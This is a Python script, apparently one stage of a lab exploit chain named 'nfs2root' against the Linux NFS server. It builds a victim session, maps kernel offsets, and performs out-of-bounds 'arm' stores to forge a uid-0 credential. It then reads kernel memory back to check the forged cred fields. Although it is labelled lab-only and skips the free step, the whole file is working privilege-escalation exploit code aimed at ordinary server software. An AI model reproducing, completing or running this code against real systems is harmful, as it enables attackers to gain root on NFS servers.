#!/usr/bin/env python3
"""arm_diag.py -- read the forged successor cred AFTER the two arm stores, to
see whether the OOB copy left a garbage cr_principal (the known
nfsd4_sequence_done -> kfree hazard).  No free is performed.

LAB ONLY.
"""
import os
import sys
import time

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2] if len(sys.argv) > 2 else "2049")
os.environ["TF_KC"] = "1"
os.environ.setdefault("TF_QUIET", "1")
os.environ.setdefault("TF_PREFLIGHT", "0")
os.environ.setdefault("BOOT_ID", "ad%d" % int(time.time()))
os.environ.setdefault("TF_LIVE_JSONL", "/tmp/ad_%s.jsonl" % os.environ["BOOT_ID"])
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]
HERE = os.path.dirname(os.path.abspath(__file__))
EXP = os.environ.get("EXP_DIR", "/home/lab/nfs2root/experiments")
for p in (EXP, HERE):
    if p not in sys.path:
        sys.path.insert(0, p)
import tf2_endgame2 as T                                      # noqa: E402
import zf_exploit3 as Z                                       # noqa: E402
import cl_util as U                                           # noqa: E402


def main():
    ch = T._new_chain()
    sid = T.build_victim(ch, None, index=0)
    offmap, _b, info = T.wire_map(ch, sid)
    if offmap is None:
        print("[!] wire_map: %s" % (info,))
        return 3
    ch.map_offsets(sid, offmap)
    sl = None
    for _ in range(4):
        sl = T.KCX.sess(sid)
        if sl:
            break
        time.sleep(2)
    if not sl:
        return 3
    h = sorted(i for i in offmap if i != info.get("anchor"))[3]
    st = U.hold_uid(ch, T, Z, sid, h, 0)
    print("[*] hold uid0 slot %d -> %s" % (h, Z.status_name(st)))
    recs = {i: U.read_slot(T, Z, sl, i) for i in sorted(offmap)}
    A = recs[h]["gi"]
    print("[*] A=%#x usage=%s anchor=%s" % (A, _u(A), info.get("anchor")))
    used = {h, info.get("anchor")}
    for w, t in ch.pairs.get(sid, []):
        if w in used or t in used:
            continue
        print("[*] pair %d->%d t.uid=%d t.gid=%d before gi=%#x pri=%#x"
              % (w, t, recs[t]["uid"], recs[t]["gid"], recs[t]["gi"],
                 recs[t]["principal"]))
        st1, _q, _x = T.store_sweep(ch, sid, w, T.C2.build_arm(T.ARM_DATALEN),
                                    "ad_arm1", 1)
        if st1 not in Z.STORE_OK:
            print("[.] arm1 %s" % Z.status_name(st1))
            continue
        st2, _q, _x = T.store_sweep(
            ch, sid, w, T.tag_short_gi(A, recs[t]["uid"], recs[t]["gid"]),
            "ad_arm2", 1)
        print("[*] arm1=%s arm2=%s" % (Z.status_name(st1), Z.status_name(st2)))
        r = U.read_slot(T, Z, sl, t)
        raw = T.KCX.read(T.KCX.q(sl + 176 + 8 * t), 0x48)
        print("[*] after arm: uid=%#x gid=%#x gi=%#x pri=%#x raw=%#x datalen=%d "
              "opcnt=%d flags=%#x"
              % (r["uid"], r["gid"], r["gi"], r["principal"], r["raw"],
                 r["datalen"], r["opcnt"], r["flags"]))
        print("[*] cred bytes: %s" % raw[8:56].hex())
        print("[*] A usage now %s" % (_u(A),))
        return 0
    print("[!] no usable pair")
    return 2


def _u(a):
    try:
        return "%s" % (__import__("struct").unpack("<iI", T.KCX.read(a, 8)),)
    except Exception:                                          # noqa: BLE001
        return "unreadable"


if __name__ == "__main__":
    sys.exit(main())
